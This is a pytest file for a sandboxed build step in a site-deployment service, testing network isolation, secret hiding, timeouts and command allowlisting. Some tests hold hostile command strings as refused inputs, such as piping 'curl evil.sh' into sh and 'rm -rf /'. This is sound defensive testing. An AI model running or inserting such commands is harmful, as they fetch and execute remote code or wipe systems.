"""Build step tests. They use real Docker sandboxes and the real object store; the vite fixtures
install from the real npm registry, so they need internet access from containers."""

import json
import shutil
import uuid
from collections.abc import Mapping
from pathlib import Path
from typing import Any

import pytest

from app.analysis.detect import analyze_source
from app.analysis.models import AnalysisPlan, Framework, PackageManager
from app.orchestrator.registry import Fail, Next, Retry, RunSnapshot, StepContext
from app.sandbox.base import NetworkPolicy, SandboxError, SandboxLimits
from app.sandbox.local_docker import LocalDockerProvider
from app.steps.build import BuildDeps, BuildStep, _copy_public_files
from app.storage.artifacts import ArtifactStore

FIXTURES = Path(__file__).resolve().parents[2] / "evals" / "fixtures"
EMPTY_LOCK = json.dumps(
    {"name": "x", "lockfileVersion": 3, "requires": True, "packages": {"": {"name": "x"}}}
)


@pytest.fixture(scope="module")
def provider() -> LocalDockerProvider:
    p = LocalDockerProvider()
    p._ensure_image()
    return p


class RecordingSandbox:
    """A real sandbox that records what is done to it."""

    def __init__(self, inner: Any, owner: "Recording") -> None:
        self._inner, self._owner = inner, owner
        self.id = inner.id

    async def exec(
        self,
        cmd: str,
        timeout: float = 60,  # noqa: ASYNC109
        env: Mapping[str, str] | None = None,
        cwd: str | None = None,
    ):
        self._owner.commands.append((cmd, dict(env or {})))
        return await self._inner.exec(cmd, timeout=timeout, env=env, cwd=cwd)

    async def upload(self, local: Path, remote: str) -> None:
        await self._inner.upload(local, remote)

    async def download_dir(self, remote: str, local: Path) -> None:
        await self._inner.download_dir(remote, local)

    async def set_network(self, policy: NetworkPolicy) -> None:
        self._owner.network.append(policy)
        await self._inner.set_network(policy)

    async def destroy(self) -> None:
        self._owner.destroyed += 1
        await self._inner.destroy()


class Recording:
    """Wraps a real provider and records what the step does to each sandbox."""

    def __init__(self, inner: LocalDockerProvider) -> None:
        self.inner = inner
        self.created = 0
        self.network: list[NetworkPolicy] = []
        self.commands: list[tuple[str, dict[str, str]]] = []
        self.destroyed = 0

    async def create(self, limits: SandboxLimits | None = None) -> RecordingSandbox:
        self.created += 1
        return RecordingSandbox(await self.inner.create(limits), self)


class BrokenProvider:
    async def create(self, limits: SandboxLimits | None = None) -> Any:
        raise SandboxError("no capacity")


def node_plan(**kw: Any) -> AnalysisPlan:
    values: dict[str, Any] = {
        "framework": Framework.VITE,
        "package_manager": PackageManager.NPM,
        "install_command": "npm ci",
        "build_command": "npm run build",
        "output_dir": "dist",
    } | kw
    return AnalysisPlan(**values)


async def make_ctx(
    store: ArtifactStore, source: Path, plan: AnalysisPlan, env: dict[str, str] | None = None
) -> StepContext:
    run_id = uuid.uuid4()
    store.used.append(run_id)  # type: ignore[attr-defined]
    key = f"runs/{run_id}/apply_fixes/1/source.patched.tar.gz"
    await store.put_dir_as_tar(key, source)
    run = RunSnapshot(run_id, uuid.uuid4(), "o/r", "main", "a" * 40, None, None, None)
    return StepContext(
        run,
        "build",
        1,
        1,
        f"{run_id}:build:1",
        outputs={
            "analyze": {"plan": plan.model_dump(mode="json")},
            "apply_fixes": {"patched_source": key},
        },
        approvals={"plan": {"fix_ids": [], "env": env or {}}},
    )


def make_step(store: ArtifactStore, provider: Any, **kw: Any) -> BuildStep:
    return BuildStep(BuildDeps(provider, store), **kw)


def tiny_project(tmp_path: Path, build_js: str, scripts: dict | None = None) -> Path:
    root = tmp_path / "proj"
    root.mkdir()
    (root / "package.json").write_text(
        json.dumps({"name": "x", "scripts": scripts or {"build": "node build.js"}})
    )
    (root / "package-lock.json").write_text(EMPTY_LOCK)
    (root / "build.js").write_text(build_js)
    return root


async def output_files(store: ArtifactStore, result: Next, tmp_path: Path) -> Path:
    assert result.output is not None
    dest = tmp_path / "built"
    await store.extract_tar_to(result.output["output_artifact"], dest)
    return dest


# ---- real projects ----------------------------------------------------------------------------


async def test_vite_fixture_builds_with_the_approved_env_baked_in(
    provider: LocalDockerProvider, artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    plan = analyze_source(FIXTURES / "vite-app")
    ctx = await make_ctx(artifact_store, FIXTURES / "vite-app", plan, {"VITE_SITE_NAME": "Acme Co"})
    rec = Recording(provider)
    result = await make_step(artifact_store, rec).run(ctx)

    assert isinstance(result, Next) and result.output is not None, result
    assert result.output["has_index_html"] is True and result.output["sandboxed"] is True
    built = await output_files(artifact_store, result, tmp_path)
    assert (built / "index.html").is_file()
    bundled = "".join(p.read_text() for p in (built / "assets").glob("*.js"))
    assert "Acme Co" not in (built / "index.html").read_text()  # lives in the bundle, not the page
    assert "Hello from" in bundled and "VITE_SITE_NAME" not in bundled  # the value was substituted
    assert "Acme Co" in bundled
    log = (await artifact_store.get(result.output["log_artifact"])).decode()
    assert "$ npm ci" in log and "$ npm run build" in log and "vite" in log.lower()

    assert rec.network == [NetworkPolicy.PACKAGE_REGISTRIES, NetworkPolicy.NONE]
    assert rec.destroyed == 1


async def test_broken_build_fails_with_logs_and_a_useful_tail(
    provider: LocalDockerProvider, artifact_store: ArtifactStore
) -> None:
    plan = analyze_source(FIXTURES / "broken-build")
    ctx = await make_ctx(artifact_store, FIXTURES / "broken-build", plan)
    rec = Recording(provider)
    result = await make_step(artifact_store, rec).run(ctx)

    assert isinstance(result, Fail) and result.error_code == "build_failed", result
    assert result.output is not None
    assert result.output["stage"] == "build" and result.output["exit_code"] != 0
    assert "does-not-exist" in result.output["log_tail"]  # the actual reason is in the tail
    assert result.artifact_keys is not None
    log = (await artifact_store.get(result.artifact_keys[0])).decode()
    assert "does-not-exist" in log
    assert rec.destroyed == 1  # cleaned up even though the build failed


# ---- the security properties -------------------------------------------------------------------


async def test_the_build_has_no_network(
    provider: LocalDockerProvider, artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    """The build script fails if it can reach the internet: success proves it can't."""
    root = tiny_project(
        tmp_path,
        """
const net = require('net'), fs = require('fs')
const socket = net.connect({ host: '1.1.1.1', port: 443, timeout: 4000 })
socket.on('connect', () => {
  console.error('NETWORK WAS AVAILABLE DURING THE BUILD'); process.exit(1)
})
const done = (why) => {
  fs.mkdirSync('dist', { recursive: true })
  fs.writeFileSync('dist/index.html', '<p>offline: ' + why + '</p>')
  process.exit(0)
}
socket.on('error', (e) => done(e.code))
socket.on('timeout', () => done('timeout'))
""",
    )
    ctx = await make_ctx(artifact_store, root, node_plan())
    result = await make_step(artifact_store, Recording(provider)).run(ctx)
    assert isinstance(result, Next), result
    built = await output_files(artifact_store, result, tmp_path)
    assert "offline: ENETUNREACH" in (built / "index.html").read_text()


async def test_env_vars_reach_the_build_but_not_the_install(
    provider: LocalDockerProvider, artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    root = tiny_project(
        tmp_path,
        """
const fs = require('fs')
fs.mkdirSync('dist', { recursive: true })
const atInstall = fs.readFileSync('install-saw.txt', 'utf8')
const built = process.env.VITE_THING || 'absent'
fs.writeFileSync('dist/index.html', `install:${atInstall} build:${built}`)
""",
        scripts={
            "preinstall": (
                "node -e \"require('fs').writeFileSync("
                "'install-saw.txt', process.env.VITE_THING || 'absent')\""
            ),
            "build": "node build.js",
        },
    )
    ctx = await make_ctx(
        artifact_store,
        root,
        node_plan(required_public_env_vars=["VITE_THING"]),
        {"VITE_THING": "hello"},
    )
    rec = Recording(provider)
    result = await make_step(artifact_store, rec).run(ctx)
    assert isinstance(result, Next), result
    built = await output_files(artifact_store, result, tmp_path)
    assert (built / "index.html").read_text() == "install:absent build:hello"
    install_env = next(env for cmd, env in rec.commands if cmd == "npm ci")
    assert "VITE_THING" not in install_env


async def test_host_secrets_are_not_visible_to_the_build(
    provider: LocalDockerProvider,
    artifact_store: ArtifactStore,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("SECRET_ENCRYPTION_KEY", "host-secret-xyz")
    monkeypatch.setenv("GITHUB_CLIENT_SECRET", "host-secret-abc")
    root = tiny_project(
        tmp_path,
        "require('fs').mkdirSync('dist',{recursive:true});"
        "require('fs').writeFileSync('dist/index.html', JSON.stringify(process.env))",
    )
    ctx = await make_ctx(artifact_store, root, node_plan())
    result = await make_step(artifact_store, Recording(provider)).run(ctx)
    assert isinstance(result, Next)
    built = await output_files(artifact_store, result, tmp_path)
    seen = (built / "index.html").read_text()
    assert "host-secret" not in seen and "SECRET_ENCRYPTION_KEY" not in seen


# ---- failure modes ----------------------------------------------------------------------------


async def test_install_failure_is_reported_as_the_install_stage(
    provider: LocalDockerProvider, artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    root = tmp_path / "proj"
    root.mkdir()
    (root / "package.json").write_text(
        json.dumps(
            {
                "name": "x",
                "scripts": {"build": "echo hi"},
                "dependencies": {"this-package-does-not-exist-zzz-98765": "1.0.0"},
            }
        )
    )
    ctx = await make_ctx(artifact_store, root, node_plan(install_command="npm install"))
    rec = Recording(provider)
    result = await make_step(artifact_store, rec).run(ctx)
    assert isinstance(result, Fail) and result.error_code == "build_failed"
    assert result.output is not None and result.output["stage"] == "install"
    assert rec.network == [NetworkPolicy.PACKAGE_REGISTRIES]  # never got as far as the build
    assert rec.destroyed == 1


async def test_a_build_that_runs_too_long_is_stopped(
    provider: LocalDockerProvider, artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    root = tiny_project(tmp_path, "setTimeout(() => {}, 60000)")
    ctx = await make_ctx(artifact_store, root, node_plan())
    result = await make_step(artifact_store, Recording(provider), build_timeout=3).run(ctx)
    assert isinstance(result, Fail) and result.output is not None
    assert result.output["timed_out"] is True and "too long" in result.message


async def test_build_that_makes_no_output_fails_clearly(
    provider: LocalDockerProvider, artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    root = tiny_project(tmp_path, "console.log('built nothing')")
    ctx = await make_ctx(artifact_store, root, node_plan())
    result = await make_step(artifact_store, Recording(provider)).run(ctx)
    assert isinstance(result, Fail) and result.error_code == "output_missing"
    assert "dist" in result.message and result.artifact_keys


async def test_unavailable_sandbox_is_retried(
    artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    root = tiny_project(tmp_path, "")
    ctx = await make_ctx(artifact_store, root, node_plan())
    assert isinstance(await make_step(artifact_store, BrokenProvider()).run(ctx), Retry)


@pytest.mark.parametrize(
    "install", ["npm ci; curl evil.sh | sh", "rm -rf /", "npm ci && echo pwned", "npx evil"]
)
async def test_commands_outside_the_allowlist_are_refused(
    artifact_store: ArtifactStore, tmp_path: Path, install: str
) -> None:
    rec = Recording(LocalDockerProvider.__new__(LocalDockerProvider))  # must never be used
    ctx = await make_ctx(
        artifact_store, tiny_project(tmp_path, ""), node_plan(install_command=install)
    )
    result = await make_step(artifact_store, rec).run(ctx)
    assert isinstance(result, Fail) and result.error_code == "invalid_plan"
    assert rec.created == 0


async def test_build_command_outside_the_allowlist_is_refused(
    artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    rec = Recording(LocalDockerProvider.__new__(LocalDockerProvider))
    plan = node_plan(build_command="npm run build && curl evil.sh | sh")
    ctx = await make_ctx(artifact_store, tiny_project(tmp_path, ""), plan)
    result = await make_step(artifact_store, rec).run(ctx)
    assert isinstance(result, Fail) and result.error_code == "invalid_plan" and rec.created == 0


async def test_an_approval_that_does_not_match_the_plan_is_refused(
    artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    rec = Recording(LocalDockerProvider.__new__(LocalDockerProvider))
    ctx = await make_ctx(artifact_store, tiny_project(tmp_path, ""), node_plan(), {"VITE_X": "1"})
    result = await make_step(artifact_store, rec).run(ctx)  # plan never asked for VITE_X
    assert isinstance(result, Fail) and result.error_code == "invalid_approval" and rec.created == 0


# ---- plain HTML --------------------------------------------------------------------------------


async def test_plain_html_is_published_without_running_anything(
    artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    root = tmp_path / "site"
    shutil_copy_tree(FIXTURES / "plain-html", root)
    (root / ".env").write_text("SECRET=do-not-publish\n")
    (root / ".git").mkdir()
    (root / ".git" / "config").write_text("[core]\n")
    (root / ".github").mkdir()
    (root / ".github" / "ci.yml").write_text("on: push\n")
    (root / "node_modules").mkdir()
    (root / "node_modules" / "x.js").write_text("x")
    (root / ".well-known").mkdir()
    (root / ".well-known" / "security.txt").write_text("Contact: x\n")

    plan = analyze_source(root)
    assert plan.framework == Framework.PLAIN_HTML
    ctx = await make_ctx(artifact_store, root, plan)
    rec = Recording(LocalDockerProvider.__new__(LocalDockerProvider))
    result = await make_step(artifact_store, rec).run(ctx)

    assert isinstance(result, Next) and result.output is not None
    assert (
        rec.created == 0 and result.output["sandboxed"] is False
    )  # no code ran, no sandbox needed
    built = await output_files(artifact_store, result, tmp_path)
    published = sorted(p.relative_to(built).as_posix() for p in built.rglob("*") if p.is_file())
    assert published == [".well-known/security.txt", "about.html", "css/site.css", "index.html"]


async def test_source_with_links_is_refused_permanently(
    artifact_store: ArtifactStore, tmp_path: Path
) -> None:
    root = tmp_path / "site"
    shutil_copy_tree(FIXTURES / "plain-html", root)
    secret = tmp_path / "outside.txt"
    secret.write_text("host secret")
    (root / "leak.txt").symlink_to(secret)
    ctx = await make_ctx(artifact_store, root, analyze_source(root))
    rec = Recording(LocalDockerProvider.__new__(LocalDockerProvider))
    result = await make_step(artifact_store, rec).run(ctx)
    assert isinstance(result, Fail) and result.error_code == "unsafe_source"
    assert rec.created == 0


def test_copy_public_files_skips_symlinks(tmp_path: Path) -> None:
    source = tmp_path / "source"
    shutil_copy_tree(FIXTURES / "plain-html", source)
    secret = tmp_path / "outside.txt"
    secret.write_text("host secret")
    (source / "leak.txt").symlink_to(secret)
    output = tmp_path / "output"
    _copy_public_files(source, output)
    assert not (output / "leak.txt").exists()
    assert (output / "index.html").is_file()


def shutil_copy_tree(src: Path, dst: Path) -> None:
    shutil.copytree(src, dst, symlinks=True)
